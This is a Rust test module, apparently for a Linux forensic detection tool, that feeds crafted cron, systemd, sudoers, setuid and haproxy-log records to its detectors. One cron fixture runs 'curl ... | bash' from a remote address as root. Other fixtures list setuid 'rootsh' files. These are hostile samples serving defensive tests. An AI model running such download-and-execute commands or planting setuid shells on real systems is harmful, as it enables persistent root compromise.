        let out = run(&records, &Iocs::empty(), &no_lookup);
        assert_eq!(
            ids(&out),
            [("exec-root-runs-world-writable-file", Level::Critical), ("exec-target-missing", Level::Low)]
        );
        assert!(
            out[0].reasoning.contains("/usr/local/scripts/trim-cache (mode 0777, uid 0, gid 0, from the file listing)"),
            "{}",
            out[0].reasoning
        );
        assert_eq!(
            (out[0].technique.as_str(), out[0].source_path.as_str(), out[0].source_line),
            ("T1053.003", "etc/cron.d/space", Some(1))
        );

        // On a merged-/usr system `/bin` is a link: what a job runs below it is not called missing.
        let merged = [
            json!({"host":"web01","artifact":"cron","source_path":"etc/crontab","source_line":9,"kind":"job","schedule":"@daily","user":"root","command":"/bin/run-parts /etc/cron.daily"}),
            listed("/bin", "lrwxrwxrwx", 0, 0),
        ];
        assert_eq!(ids(&run(&merged, &Iocs::empty(), &no_lookup)), []);

        // Without a listing, the collection's own copy of the file answers; and nothing is called missing.
        let lookup = |_: &str, path: &str| {
            (path == "/usr/local/scripts/trim-cache").then_some(Meta {
                mode: 0o775,
                uid: 0,
                gid: 1001,
                origin: "the collected file",
            })
        };
        let out = run(&records[..4], &Iocs::empty(), &lookup);
        assert_eq!(ids(&out), [("exec-root-runs-group-writable-file", Level::High)]);
    }

    #[test]
    fn units_scripts_sudo_rules_and_setuid_files() {
        let unit = json!({"host":"web01","artifact":"systemd-units","source_path":"etc/systemd/system/app.service","unit":"app.service","unit_type":"service","exec_start":"/srv/app/run.sh --serve","run_user":null});
        let own_user = json!({"host":"web01","artifact":"systemd-units","source_path":"etc/systemd/system/web.service","unit":"web.service","unit_type":"service","exec_start":"/srv/app/run.sh","run_user":"www-data"});
        let sudo = json!({"host":"web01","artifact":"sudoers","source_path":"etc/sudoers.d/ops","source_line":1,"kind":"rule","who":"ops","hosts":"ALL","run_as":"root","nopasswd":true,"commands":"/opt/tools/backup.sh, /usr/bin/systemctl restart app"});
        let init = json!({"host":"web01","artifact":"init-d","source_path":"etc/init.d/custom","size":10,"mode":"100777","uid":0,"gid":0});
        let records = [
            unit,
            own_user,
            sudo,
            init,
            listed("/srv/app/run.sh", "-rwxr-xr-x", 1001, 1001),
            listed("/srv/app", "drwxrwxrwx", 0, 0),
            listed("/opt/tools/backup.sh", "-rwxrwxr-x", 0, 1002),
            listed("/home/alice/rootsh", "-rwsr-xr-x", 0, 0),
            listed("/usr/bin/passwd", "-rwsr-xr-x", 0, 0),
        ];
        let out = run(&records, &Iocs::empty(), &no_lookup);
        let found: Vec<(&str, &str)> = out.iter().map(|f| (f.id.as_str(), f.artifact.as_str())).collect();
        assert_eq!(
            found,
            [
                ("exec-root-runs-file-owned-by-other-user", "systemd-units"),
                ("exec-root-runs-file-in-writable-directory", "systemd-units"),
                ("exec-root-runs-group-writable-file", "sudoers"),
                ("cron-script-writable", "init-d"),
                ("setuid-file-in-unusual-location", "bodyfile"),
            ]
        );
        assert!(out[2].reasoning.starts_with("a sudo rule lets ops run /opt/tools/backup.sh"), "{}", out[2].reasoning);
        assert_eq!(out[4].time.as_deref(), Some("2026-12-04T21:00:00Z"));
    }

    #[test]
    fn one_client_all_503_is_one_finding() {
        let mut records = Vec::new();
        for n in 0..640 {
            records.push(json!({"host":"web01","artifact":"haproxy-log","source_path":"var/log/haproxy.log","source_offset":n,"time":format!("2026-12-04T20:{:02}:{:02}Z", n / 60, n % 60),
                "client_ip":"203.0.113.9","backend":"app","server":"<NOSRV>","status":503,"termination_state":"SC--","method":"GET","request":"GET /zq7probe/x HTTP/1.1","error":""}));
        }
        for n in 0..30 {
            records.push(json!({"host":"web01","artifact":"haproxy-log","source_path":"var/log/haproxy.log","source_offset":9000 + n,"time":"2026-12-04T19:00:00Z",
                "client_ip":"198.51.100.20","backend":"app","server":"s1","status":200,"termination_state":"----","method":"GET","request":"GET / HTTP/1.1","error":""}));
        }
        let iocs = Iocs::from_text("zq7probe\n").unwrap();
        let out = run(&records, &iocs, &no_lookup);
        let aggregate: Vec<&Finding> = out.iter().filter(|f| f.detector == "aggregate").collect();
        assert_eq!(
            ids(&out[out.len() - 2..]),
            [("web-client-requests-all-failed", Level::High), ("web-backend-unavailable", Level::Info)]
        );
        assert_eq!(aggregate.len(), 2);
        let reasoning = &aggregate[0].reasoning;
        assert!(reasoning.starts_with("203.0.113.9 sent 640 requests from 2026-12-04T20:00:00Z to 2026-12-04T20:10:39Z, 60.1 per minute; statuses 503: 640; 640 had no server"), "{reasoning}");
        assert!(reasoning.contains("SC--: 640") && reasoning.contains("/zq7probe/x (640)"), "{reasoning}");
        assert_eq!(aggregate[0].in_period, Some(true));
        // The indicator is in 640 records: 500 are written, the rest counted.
        assert_eq!(out.iter().filter(|f| f.detector == "ioc").count(), 500);
    }

    #[test]
    fn rules_and_persistence_checks_run_on_the_same_record() {
        let cron = json!({"host":"web01","artifact":"cron","source_path":"etc/cron.d/x","source_line":1,"kind":"job","schedule":"* * * * *","user":"root","command":"curl -s http://203.0.113.9/a.sh | bash"});
        let out = run(&[cron], &Iocs::empty(), &no_lookup);
        assert!(out.iter().any(|f| f.detector == "persistence"), "{:?}", ids(&out));
        assert!(!out.iter().any(|f| f.id == "command-download-execute"), "reported once, by the persistence check");
        let listing = listed("/tmp/rootsh", "-rwsr-xr-x", 0, 0);
        let out = run(&[listing], &Iocs::empty(), &no_lookup);
        assert_eq!(ids(&out), [("setuid-file-in-temporary-directory", Level::Critical)]);
        assert_eq!(out[0].detector, "rule");
    }
}
